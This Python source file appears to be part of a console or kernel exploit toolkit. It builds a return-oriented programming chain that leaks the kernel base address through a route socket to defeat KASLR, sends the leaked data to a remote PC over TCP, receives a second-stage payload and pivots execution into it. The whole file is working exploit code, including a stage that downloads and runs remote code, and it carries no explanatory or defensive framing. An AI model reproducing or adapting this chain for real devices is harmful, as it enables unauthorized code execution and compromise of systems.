"""KASLR leak: route socket trick to leak kernel base, then load payload."""
from rop import AF_ROUTE, SOCK_RAW, Rop, build_rtm_get


def build_kaslr_leak(N, LC, LK_base, base, conn_fd_addr, payload_dest,
                     payload_size, fw=None):
    """KASLR leak → send leak to PC → recvfrom payload → pivot to it.

    conn_fd_addr: where the exploit stored the TCP conn_fd (BUF+0x1000).
    payload_dest: where to read payload into (BUF+0x40000).
    payload_size: exact byte count the host will send (for MSG_WAITALL).
    Uses recvfrom with MSG_WAITALL to reliably receive the full payload
    even over Wi-Fi. Must fit in 1280 bytes.
    """
    r = Rop(N, LC, LK_base, base, fw=fw)

    # ── Route socket via raw LK_SOCKET syscall ──
    # LK_SOCKET(domain, type, proto) — 3 args only, no Sony wrapper
    r.set_args(AF_ROUTE, SOCK_RAW, 0)
    r.call_lk('socket')

    s_w = r.store_slot()
    s_r = r.store_slot()

    # write(route_fd, rtm_buf, 0x1EF)
    t_w = r.target()
    r.pop_rdi(0)
    r.pop_rdx(0x1EF)
    rsi_w = r.pos() + 8
    r.pop_rsi(0)
    r.call_lk('write')

    # usleep(100ms) — let kernel process the route lookup
    r.sleep(100000)

    # read(route_fd, rtm_buf, 0x1EF) — same buffer
    t_r = r.target()
    r.pop_rdi(0)
    r.pop_rdx(0x1EF)
    rsi_r = r.pos() + 8
    r.pop_rsi(0)
    r.call_lk('read')

    r.link(s_w, t_w); r.link(s_r, t_r)

    # sendnotif("KASLR OK")
    notif1 = r.pos() + 8
    r.pop_rdi(0)
    r.call_n(r.fw.sn['sendnotif'])

    # ── memcpy conn_fd → tcp_write fd slot ──
    r.nop()  # align memcpy to even index
    mcpy1_dst = r.pos() + 8
    r.set_args(0, conn_fd_addr, 8)
    r.call_n(r.fw.sn['plt_memcpy'])

    # ── memcpy conn_fd → tcp_read fd slot ──
    r.nop()
    mcpy2_dst = r.pos() + 8
    r.set_args(0, conn_fd_addr, 8)
    r.call_n(r.fw.sn['plt_memcpy'])

    # ── write(conn_fd, rtm_buf, 0x1EF) → send full leak buffer to PC ──
    tcp_w_fd = r.target()
    r.pop_rdi(0)              # fd (patched by memcpy1)
    r.pop_rdx(0x1EF)
    rsi_send = r.pos() + 8
    r.pop_rsi(0)              # → rtm_buf (leaked data)
    r.call_lk('write')

    # ── recvfrom(conn_fd, payload_dest, payload_size, MSG_WAITALL, NULL, NULL) ──
    # MSG_WAITALL blocks until all bytes arrive — no partial reads on Wi-Fi.
    MSG_WAITALL = 0x40
    SYS_RECVFROM = 0x1D

    r.align()
    r.set_r8(0)

    r.pop_rax(SYS_RECVFROM)
    tcp_r_fd = r.target()
    r.pop_rdi(0)              # fd (patched by memcpy2)
    if r.fw.lc.get('pop_rdx') is None:
        r.pop_rdx(payload_size)
        rsi_recv = r.pos() + 8
        r.pop_rsi(0)          # → payload_dest (patched below)
    else:
        rsi_recv = r.pos() + 8
        r.pop_rsi(0)          # → payload_dest (patched below)
        r.pop_rdx(payload_size)
    r.pop_rcx(MSG_WAITALL)
    r.qw(LK_base + r.fw.lk['clean_syscall'])

    # pivot to payload
    pivot_base = r.pos() + 8
    r.pop_rdi(0)
    r.pivot()

    # ── Patch memcpy destinations ──
    r.set(mcpy1_dst, r.addr(tcp_w_fd))
    r.set(mcpy2_dst, r.addr(tcp_r_fd))

    # ── Data section ──
    rtm_off = r.place(build_rtm_get())
    msg1_off = r.place(b'KASLR OK\x00')

    # Patch data references
    r.set(rsi_w, r.addr(rtm_off))
    r.set(rsi_r, r.addr(rtm_off))
    r.set(rsi_send, r.addr(rtm_off))
    r.set(notif1, r.addr(msg1_off))
    r.set(rsi_recv, payload_dest)
    r.set(pivot_base, payload_dest)

    return r.build(auto_ending=False)  # pivots to payload chain
